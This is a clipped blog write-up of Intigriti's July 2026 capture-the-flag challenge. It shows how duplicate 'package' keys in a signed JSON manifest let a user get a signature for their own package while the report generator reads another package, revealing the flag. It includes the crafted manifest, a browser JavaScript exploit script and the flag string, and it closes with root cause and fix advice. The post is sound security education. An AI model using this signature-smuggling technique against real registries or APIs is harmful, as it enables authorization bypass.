---
title: "Two Parsers, One JSON and a Flag: Intigriti’s July 2026 Challenge"
source: https://blog.himanshuanand.com/2026/08/two-parsers-one-json-and-a-flag-intigritis-july-2026-challenge/
source_host: blog.himanshuanand.com
clip_date: 2026-12-17T10:38:04+08:00
trace_id: 76ab1209-38f4-4271-b80b-c5f40f58eeec
content_hash: f0990f18df0095f7bb59995082ea6c989ce9f2f4dcd408348115c137c3ae90f5
status: synced
tags:
  - CTF
  - 漏洞分析
series: null
feed_source: Himanshu Anand·内核/V8漏洞研究
ai_summary: TL;DR：同一份 base64 JSON 被两个解析器读取，它们对重复键取首还是取尾存在分歧，于是签名时校验的是我自己的包，生成报告时用的却是 @core/security-notes，最终取得 flag。
ai_summary_style: key-points
images_status:
  total: 4
  succeeded: 4
  failed_urls: []
notion_page_id: 43975244-d011-8155-8310-c119ddeecf45
ioc: null
---

> 💡 **AI 总结（key-points）**
>
> TL;DR：同一份 base64 JSON 被两个解析器读取，它们对重复键取首还是取尾存在分歧，于是签名时校验的是我自己的包，生成报告时用的却是 @core/security-notes，最终取得 flag。
> 
> - **目标：** Intigriti 2026 年 7 月挑战“Canonically Yours”提供一个迷你包仓库 Registry Observatory；flag 藏在 `@core/security-notes` 的兼容性报告里，但签名接口只允许为自己的私有命名空间签名。
> - **正常流程：** 先准备 manifest JSON，再做 Base64 编码，随后依次执行 `POST /api/manifests/sign` 取签名、`POST /api/publications` 发布、`GET /api/publications/<id>` 读报告；若把 `scope` 直接改成 `core`，会返回 `"Manifest could not be approved."`。
> - **核心手法：** 在 manifest 顶层**重复** `package` 键：第一个填自己的 scope（签名器取首个，放行），第二个填 `{scope:"core", name:"security-notes"}`（报告生成器取末尾）；在同一个 package 对象内部重复 `scope` 会失败，把 `core` 放在前面也会被签名校验驳回，这说明分歧只发生在 `package` 这一层。
> - **实现细节：** `JSON.stringify` 会静默丢弃重复键，必须手写原始 JSON 字符串再自行 Base64；脚本先 `GET /api/me` 取 `csrf_token` 和 `user.namespace`，再带上 `x-csrf-token` 请求头依次调用签名、发布和报告接口，签名返回 201 后，报告正文里的 release notes 就是 flag。
> - **成因与修复：** 这是典型的解析器差异（JSON 重复键混淆），签名覆盖的内容与实际执行的语义不是同一份数据，现实中曾造成鉴权绕过与签名走私；修复方法很直接：只用一个解析器、显式拒绝重复键，并对签名所覆盖的精确字节执行操作。

## Two Parsers, One JSON, and a Flag

Intigriti’s July challenge is called **“Canonically Yours”** and the whole bug is one silly question: what happens when you put the same key in a JSON object twice? Turns out two different bits of code answer that differently and that gap give you the flag.

```fallback
INTIGRITI{019f8700-4613-74fb-923e-781903e4bee9}
```

![The challenge landing page](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/724c3c372853a934.png)

## The app

Its a mini package registry called **Registry Observatory**. You register you get a private namespace like `haxn1ke0ucd-36e784ea` and you can generate signed “compatibility reports” for packages you own. The flag lives in a report for a package you do **not** own.

![The app, asking us to make an account](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/41386f665de57a17.png)

A quick read of the app “Observatory archive” endpoints tells you the target for free: there is a `security-notes` package in platform scope called `core` the treasure is `@core/security-notes`.

## Normal workflow

1.  Build a small JSON “manifest” describing the package.
2.  Base64 it and send it to `POST /api/manifests/sign`. The server checks it and, if it likes it, signs it.
3.  Send the same manifest plus the approval to `POST /api/publications`.
4.  Read the report at `GET /api/publications/<id>`.

The manifest looks like this:

```json
{
  "package":  { "scope": "haxn1ke0ucd-36e784ea", "name": "hello-world", "version": "1.0.0" },
  "metadata": { "description": "Compatibility check", "visibility": "private" },
  "operation": "preflight"
}
```

The sign step is the bouncer It only signs manifests for packages you actually own swapping `scope` to `core` gets you a flat `"Manifest could not be approved."`

![The Manifest Studio, where the signing happens](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ca6ac3f278e08ba0.png)

## Trick

The title says it: **canonicalization** it kinda mostly means two pieces of code read the same input differently. The reproduction steps even mention your namespace going in the **“first”** package object which means there can be a second one.

So send the `package` key **twice**:

```json
{
  "package": { "scope": "haxn1ke0ucd-36e784ea", "name": "hello-world", "version": "1.0.0" },
  "package": { "scope": "core", "name": "security-notes", "version": "1.0.0" },
  "metadata": { "description": "x", "visibility": "private" },
  "operation": "preflight"
}
```

The bet: the **signer** reads the **first** `package` (mine, so it approves) and the **report generator** reads the **last** `package` (`@core/security-notes` it builds that report). Same bytes, two readers with two answers.

you cannot use `JSON.stringify`, it silently drops the duplicate key, So You have to build the raw JSON as a plain string and Base64 that yourself.

```javascript
const me = await (await fetch('/api/me', {credentials:'same-origin'})).json();
const csrf = me.csrf_token, ns = me.user.namespace;
const b64 = s => { const d = new TextEncoder().encode(s); let m=''; d.forEach(c=>m+=String.fromCharCode(c)); return btoa(m); };
const call = (p, body) => fetch('/api'+p, { method:'POST', headers:{'content-type':'application/json','x-csrf-token':csrf}, credentials:'same-origin', body:JSON.stringify(body) }).then(r=>r.json());

const manifest =
`{
  "package": { "scope": "${ns}", "name": "hello-world", "version": "1.0.0" },
  "package": { "scope": "core", "name": "security-notes", "version": "1.0.0" },
  "metadata": { "description": "x", "visibility": "private" },
  "operation": "preflight"
}`;
const mb64 = b64(manifest);

const sign = await call('/manifests/sign', { manifest_b64: mb64 });
const pub  = await call('/publications', { manifest_b64: mb64, ...sign });
const report = await (await fetch('/api/publications/'+pub.publication_id, {credentials:'same-origin'})).json();
console.log(report);
```

The sign step returns `201`, the report comes back for `@core/security-notes` and its release notes are the flag.

![The report for @core/security-notes with the flag](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/d6b77ead2b6b474e.png)

## My Failed attempts (the useful part)

Two quick dead ends that pin down exactly how the bug works: putting `core` **first** gets rejected at signing (the bouncer reads the first key and bounces you) and duplicating `scope` **inside** one package object also fails the two parsers split at the `package` level not deeper.

## The root cause

The same signed blob was read by two JSON parsers that disagree on duplicate keys. One kept the first value and the other kept the last. The signature was valid it just covered the wrong half of the message. This class of bug is a **parser differential** (JSON duplicate-key confusion) and it has caused real auth bypasses and signature-smuggling in the wild. The fix is boring: use one parser, reject duplicate keys instead of guessing and act on the exact bytes you signed.

Thanks to Intigriti and [@silent_web3\_](https://x.com/silent_web3_) for a clever one. Go read your JSON parsers, they might not agree with each other.
